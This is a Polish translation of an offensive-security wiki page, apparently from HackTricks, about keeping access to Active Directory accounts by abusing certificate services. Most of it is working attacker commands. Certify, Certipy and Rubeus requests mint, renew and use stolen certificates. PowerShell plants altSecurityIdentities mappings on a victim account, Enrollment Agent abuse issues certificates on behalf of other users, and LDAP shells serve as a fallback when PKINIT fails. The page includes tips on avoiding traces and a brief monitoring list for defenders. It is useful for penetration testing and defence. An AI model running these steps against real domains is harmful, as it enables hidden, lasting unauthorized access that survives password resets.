# <span class="translation-source-anchor" id="ad-cs-account-persistence"></span>Utrzymywanie dostępu do konta w AD CS

{{#include ../../../banners/hacktricks-training.md}}

**To krótkie podsumowanie rozdziałów o utrzymywaniu dostępu do kont z tych świetnych badań [https://specterops.io/assets/resources/Certified_Pre-Owned.pdf](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)**<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="understanding-active-user-credential-theft-with-certificates--persist1"></span>Zrozumienie kradzieży poświadczeń aktywnego użytkownika za pomocą certyfikatów – PERSIST1

W sytuacji, gdy użytkownik może zażądać certyfikatu umożliwiającego uwierzytelnianie w domenie, atakujący może zażądać i wykraść taki certyfikat, aby utrzymać dostęp do sieci. Domyślnie szablon `User` w usłudze Active Directory umożliwia takie żądania, choć czasami może być wyłączony.<sup>[[3]](#references)[[7]](#references)</sup>

Za pomocą [Certify](https://github.com/GhostPack/Certify) lub [Certipy](https://github.com/ly4k/Certipy) można wyszukać włączone szablony umożliwiające uwierzytelnianie klienta, a następnie zażądać certyfikatu:

```bash
# Enumerate client-auth capable templates
Certify.exe find /clientauth

# Newer Certify 2.0 syntax with filtering to enabled client-auth templates
Certify.exe enum-templates --filter-enabled --filter-client-auth --hide-admins

# Request a user cert from an Enterprise CA (current user context)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User

# Using Certipy (RPC/DCOM/WebEnrollment supported). Saves a PFX by default
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' -template 'User' -out user.pfx
```

Możliwości certyfikatu wynikają z tego, że pozwala on uwierzytelniać się jako użytkownik, do którego należy, niezależnie od zmian hasła, o ile certyfikat pozostaje ważny.

Można przekonwertować PEM na PFX i użyć go do uzyskania TGT:

```bash
# Convert PEM returned by Certify to PFX
openssl pkcs12 -in cert.pem -keyex -CSP "Microsoft Enhanced Cryptographic Provider v1.0" -export -out cert.pfx

# Use certificate for PKINIT and inject the TGT
Rubeus.exe asktgt /user:john /certificate:C:\Temp\cert.pfx /password:CertPass! /ptt

# Or with Certipy
certipy auth -pfx user.pfx -dc-ip 10.0.0.10
```

> Uwaga: w połączeniu z innymi technikami (zob. sekcje THEFT) uwierzytelnianie oparte na certyfikatach zapewnia trwały dostęp bez ingerencji w LSASS, nawet w kontekście bez podwyższonych uprawnień.

## <span class="translation-source-anchor" id="gaining-machine-persistence-with-certificates---persist2"></span>Uzyskiwanie trwałego dostępu do komputera za pomocą certyfikatów – PERSIST2

Jeśli atakujący ma podwyższone uprawnienia na hoście, może zarejestrować konto komputera przejętego systemu, korzystając z domyślnego szablonu `Machine`. Uwierzytelnianie jako komputer umożliwia użycie S4U2Self dla usług lokalnych i może zapewnić trwały dostęp do hosta:<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Request a machine certificate as SYSTEM
Certify.exe request /ca:dc.theshire.local\theshire-DC-CA /template:Machine /machine

# Authenticate as the machine using the issued PFX
Rubeus.exe asktgt /user:HOSTNAME$ /certificate:C:\Temp\host.pfx /password:Passw0rd! /ptt
```

## <span class="translation-source-anchor" id="extending-persistence-through-certificate-renewal---persist3"></span>Przedłużanie trwałego dostępu przez odnawianie certyfikatów – PERSIST3

Wykorzystanie okresów ważności i odnawiania szablonów certyfikatów pozwala atakującemu utrzymać długotrwały dostęp. Jeśli masz wcześniej wydany certyfikat i jego klucz prywatny, możesz odnowić go przed wygaśnięciem, aby uzyskać nowe, długoterminowe poświadczenie bez pozostawiania dodatkowych śladów żądań powiązanych z pierwotnym podmiotem.<sup>[[3]](#references)[[7]](#references)</sup>

```bash
# Renewal with Certipy (works with RPC/DCOM/WebEnrollment)
# Provide the existing PFX and target the same CA/template when possible
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
            -template 'User' -pfx user_old.pfx -renew -out user_renewed.pfx

# Native Windows renewal with certreq
# (use the serial/thumbprint of the cert to renew; reusekeys preserves the keypair)
certreq -enroll -user -cert <SerialOrID> renew [reusekeys]
```

> Wskazówka operacyjna: monitoruj okresy ważności plików PFX będących w posiadaniu atakującego i odnawiaj je z wyprzedzeniem. Odnowienie może również spowodować, że zaktualizowane certyfikaty będą zawierały nowoczesne rozszerzenie mapowania SID, dzięki czemu pozostaną użyteczne przy bardziej rygorystycznych regułach mapowania kontrolerów domeny (zob. następna sekcja).

## <span class="translation-source-anchor" id="planting-explicit-certificate-mappings-altsecurityidentities--persist4"></span>Dodawanie jawnych mapowań certyfikatów (altSecurityIdentities) – PERSIST4

Jeśli możesz zapisywać atrybut `altSecurityIdentities` konta docelowego, możesz jawnie przypisać do tego konta kontrolowany przez atakującego certyfikat. Takie mapowanie przetrwa zmianę hasła, a przy użyciu silnych formatów mapowania będzie działać również przy nowoczesnych mechanizmach wymuszania po stronie kontrolera domeny.<sup>[[2]](#references)</sup>

Ogólny przebieg:

1. Uzyskaj lub wystaw kontrolowany przez siebie certyfikat uwierzytelniania klienta (np. zarejestruj szablon `User` jako siebie).
2. Wyodrębnij z certyfikatu silny identyfikator (Issuer+Serial, SKI lub SHA1-PublicKey).
3. Dodaj jawne mapowanie na koncie ofiary w atrybucie `altSecurityIdentities`, używając tego identyfikatora.
4. Uwierzytelnij się za pomocą certyfikatu; kontroler domeny przypisze go do ofiary na podstawie jawnego mapowania.

Przykład (PowerShell) użycia silnego mapowania Issuer+Serial:

```powershell
# Example values - reverse the issuer DN and serial as required by AD mapping format
$Issuer  = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SerialR = '1200000000AC11000000002B' # reversed byte order of the serial
$Map     = "X509:<I>$Issuer<SR>$SerialR"

# Add mapping to victim. Requires rights to write altSecurityIdentities on the object
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Następnie uwierzytelnij się za pomocą pliku PFX. Certipy uzyska TGT bezpośrednio:

```bash
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10

# If PKINIT is unavailable on the DC, reuse the same persisted cert via Schannel/LDAPS
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell
```

### <span class="translation-source-anchor" id="building-strong-altsecurityidentities-mappings"></span>Tworzenie silnych mapowań `altSecurityIdentities`

W praktyce mapowania **Issuer+Serial** i **SKI** to najłatwiejsze do utworzenia silne formaty na podstawie certyfikatu będącego w posiadaniu atakującego. Ma to znaczenie po **11 lutego 2025 r.**, gdy kontrolery domeny domyślnie przechodzą do trybu **Full Enforcement** , a słabe mapowania przestają być niezawodne.<sup>[[1]](#references)</sup>

```bash
# Extract issuer, serial and SKI from a cert/PFX
openssl pkcs12 -in attacker_user.pfx -clcerts -nokeys -out attacker_user.crt
openssl x509 -in attacker_user.crt -noout -issuer -serial -ext subjectKeyIdentifier
```

```powershell
# Example strong SKI mapping for a user or computer object
$Map = 'X509:<SKI>9C4D7E8A1B2C3D4E5F60718293A4B5C6D7E8F901'
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
# Set-ADComputer -Identity 'WS01$' -Add @{altSecurityIdentities=$Map}
```

Uwagi
- Używaj wyłącznie silnych typów mapowania: `X509IssuerSerialNumber`, `X509SKI` lub `X509SHA1PublicKey`. Słabe formaty (Subject/Issuer, tylko Subject, adres e-mail RFC822) są przestarzałe i mogą być blokowane przez zasady kontrolera domeny.
- Mapowanie działa zarówno na obiektach **użytkowników** , jak i **komputerów** , więc uprawnienie do zapisu atrybutu `altSecurityIdentities` konta komputera wystarczy, by utrwalić dostęp jako ta maszyna.
- Łańcuch certyfikatów musi prowadzić do głównego urzędu certyfikacji zaufanego przez kontroler domeny. Urzędy certyfikacji przedsiębiorstwa w NTAuth są zwykle zaufane; niektóre środowiska ufają również publicznym urzędom certyfikacji.
- Uwierzytelnianie Schannel nadal przydaje się do utrzymania dostępu, nawet gdy PKINIT zawodzi, ponieważ kontroler domeny nie ma EKU Smart Card Logon lub zwraca `KDC_ERR_PADATA_TYPE_NOSUPP`.

#### <span class="translation-source-anchor" id="2025-issuersid-explicit-mappings"></span>Jawne mapowania `Issuer/SID` w wersji 2025+

Na kontrolerach domeny **Windows Server 2022+** z poprawką zabezpieczeń z **9 września 2025 r.** firma Microsoft dodała kolejny silny jawny format mapowania, atrakcyjny do utrzymania dostępu, ponieważ pozostaje skuteczny po ponownym wystawieniu certyfikatu przez ten sam urząd certyfikacji:<sup>[[6]](#references)</sup>

```powershell
# Same issuer formatting rules as Issuer+Serial
$Issuer = 'DC=corp,DC=local,CN=CORP-DC-CA'
$SID    = 'S-1-5-21-1111111111-2222222222-3333333333-1105'
$Map    = "X509:<I>$Issuer<SID>$SID"
Set-ADUser -Identity 'victim' -Add @{altSecurityIdentities=$Map}
```

Z operacyjnego punktu widzenia różni się on od starszych silnych formatów:
- `Issuer+Serial` wskazuje **jeden konkretny certyfikat**.
- `SKI` / `SHA1-PUKEY` wskazują **jedną parę kluczy**.
- `Issuer/SID` wskazuje **wystawiający urząd certyfikacji + docelowy identyfikator SID**, więc odnowione lub ponownie wystawione certyfikaty z tego samego urzędu certyfikacji nadal działają bez konieczności ponownej modyfikacji `altSecurityIdentities`.

Wymagania i zastrzeżenia
- Certyfikat używany do logowania musi faktycznie zawierać identyfikator SID docelowego konta w rozszerzeniu zabezpieczeń SID.
- Ten format nie przydaje się w przypadku certyfikatów w stylu `ESC9` / `ESC16`, które nie zawierają rozszerzenia SID; w takich przypadkach należy użyć `Issuer+Serial`, `SKI` lub `SHA1-PUKEY`.

Więcej informacji o słabych jawnych mapowaniach i ścieżkach ataku:


{{#ref}}
domain-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="enrollment-agent-as-persistence--persist5"></span>Agent rejestracji jako sposób utrzymania dostępu – PERSIST5

Jeśli uzyskasz prawidłowy certyfikat Certificate Request Agent/Enrollment Agent, możesz w dowolnym momencie wystawiać nowe certyfikaty umożliwiające logowanie w imieniu użytkowników, a plik PFX agenta przechowywać offline jako token utrwalający dostęp. Przebieg nadużycia:<sup>[[7]](#references)</sup>

```bash
# Request an Enrollment Agent cert (requires template rights)
Certify.exe request /ca:CA-SERVER\CA-NAME /template:"Certificate Request Agent"

# Mint a user cert on behalf of another principal using the agent PFX
Certify.exe request /ca:CA-SERVER\CA-NAME /template:User \
                   /onbehalfof:CORP\\victim /enrollcert:C:\Temp\agent.pfx /enrollcertpw:AgentPfxPass

# Or with Certipy
certipy req -u 'john@corp.local' -p 'Passw0rd!' -ca 'CA-SERVER\CA-NAME' \
           -template 'User' -on-behalf-of 'CORP/victim' -pfx agent.pfx -out victim_onbo.pfx
```

Aby usunąć ten mechanizm utrzymania dostępu, trzeba unieważnić certyfikat agenta lub odebrać uprawnienia do szablonu.

Uwagi operacyjne
- Nowsze wersje `Certipy` obsługują zarówno `-on-behalf-of`, jak i `-renew`, dzięki czemu atakujący posiadający plik PFX agenta rejestracji może wystawiać, a następnie odnawiać certyfikaty podrzędne bez ponownego kontaktu z pierwotnym kontem docelowym.<sup>[[4]](#references)</sup>
- Jeśli pobranie TGT oparte na PKINIT nie jest możliwe, uzyskany certyfikat wystawiony w imieniu użytkownika nadal nadaje się do uwierzytelniania Schannel za pomocą `certipy auth -pfx victim_onbo.pfx -dc-ip 10.0.0.10 -ldap-shell`.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="using-persisted-certificates-when-pkinit-fails"></span>Korzystanie z utrwalonych certyfikatów, gdy PKINIT zawodzi

Jeśli kontroler domeny (DC) nie ma certyfikatu obsługującego logowanie za pomocą karty inteligentnej, logowanie certyfikatem przez PKINIT może zakończyć się błędem `KDC_ERR_PADATA_TYPE_NOSUPP`. Nie oznacza to jednak **końca** mechanizmu utrwalania dostępu: ten sam plik PFX często nadal umożliwia dostęp LDAP uwierzytelniany za pomocą Schannel.<sup>[[5]](#references)</sup>

```bash
# LDAPS / Schannel shell as the mapped principal
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell

# LDAP StartTLS fallback if 636 is filtered but 389/TLS is reachable
certipy auth -pfx attacker_user.pfx -dc-ip 10.0.0.10 -ldap-shell -ldap-scheme ldap -ldap-port 389
```

Jest to szczególnie przydatne po PERSIST4/PERSIST5, ponieważ możesz nadal działać w systemie Linux/macOS i łączyć to z innymi działaniami utrwalającymi dostęp do katalogu, takimi jak dodawanie [poświadczeń shadow](../acl-persistence-abuse/shadow-credentials.md) lub edytowanie atrybutów delegowania z prawem zapisu.

## <span class="translation-source-anchor" id="2025-strong-certificate-mapping-enforcement-impact-on-persistence"></span>Wymuszanie silnego mapowania certyfikatów w 2025 r.: wpływ na utrwalanie dostępu

Aktualizacja Microsoft KB5014754 wprowadziła wymuszanie silnego mapowania certyfikatów na kontrolerach domeny. Od **11 lutego 2025 r.** kontrolery domeny domyślnie stosują **pełne wymuszanie** w przypadku słabych lub niejednoznacznych mapowań, a od czasu aktualizacji zabezpieczeń z **9 września 2025 r.** zaktualizowane kontrolery domeny nie obsługują już dawnego mechanizmu awaryjnego trybu zgodności.<sup>[[1]](#references)</sup> Praktyczne konsekwencje:

- Certyfikaty sprzed 2022 r., które nie zawierają rozszerzenia mapowania SID, mogą nie działać przy mapowaniu niejawnym, gdy kontrolery domeny stosują pełne wymuszanie. Atakujący mogą utrzymać dostęp, odnawiając certyfikaty za pośrednictwem AD CS (aby uzyskać rozszerzenie SID) albo dodając silne jawne mapowanie w atrybucie `altSecurityIdentities` (PERSIST4).
- Jawne mapowania wykorzystujące silne formaty (`Issuer+Serial`, `SKI`, `SHA1-PUKEY` oraz na nowoczesnych kontrolerach domeny `Issuer/SID`) nadal działają. Słabe formaty (Issuer/Subject, tylko Subject, RFC822) mogą być blokowane i należy ich unikać przy utrwalaniu dostępu.
- Jeśli słabe mapowania nadal wydają się działać, załóż, że korzystasz z niezałatanej poprawką lub inaczej skonfigurowanej kontrolery domeny, a nie z niezawodnej, długoterminowej metody utrwalania dostępu.
- Ścieżki wystawiania certyfikatów w stylu `ESC9` / `ESC16`, które pomijają rozszerzenie SID, uniemożliwiają użycie `Issuer/SID`. W praktyce opcją utrwalania dostępu stają się więc zapasowe silne mapowania albo odnowienie certyfikatu przy użyciu zwykłego szablonu.

Administratorzy powinni monitorować i zgłaszać alerty dotyczące:
- Zmian w atrybucie `altSecurityIdentities` oraz wystawiania i odnawiania certyfikatów agenta rejestracji i użytkownika.
- Dzienników wystawiania certyfikatów przez CA pod kątem żądań wystawienia w imieniu innych osób oraz nietypowych schematów odnowień.

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Pomoc techniczna Microsoft – KB5014754: Zmiany w uwierzytelnianiu opartym na certyfikatach na kontrolerach domeny systemu Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [2] [SpecterOps – technika nadużycia ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [3] [Wiki GhostPack/Certify – techniki utrwalania dostępu do kont](https://github.com/GhostPack/Certify/wiki/2-%E2%80%90-Account-Persistence-Techniques)
- [4] [Wiki Certipy – dokumentacja poleceń](https://github.com/ly4k/Certipy/wiki/08-%E2%80%90-Command-Reference)
- [5] [Almond Offensive Security – Uwierzytelnianie za pomocą certyfikatów, gdy PKINIT nie jest obsługiwane](https://offsec.almond.consulting/authenticating-with-certificates-when-pkinit-is-not-supported.html)
- [6] [Microsoft Community Hub – Wprowadzenie nowego AltSecID Issuer/SID](https://techcommunity.microsoft.com/blog/publicsectorblog/introducing-a-new-issuersid-altsecid/4454231)
- [7] [SpecterOps – Certified Pre-Owned: nadużywanie usług certyfikatów Active Directory](https://specterops.io/assets/resources/Certified_Pre-Owned.pdf)

{{#include ../../../banners/hacktricks-training.md}}
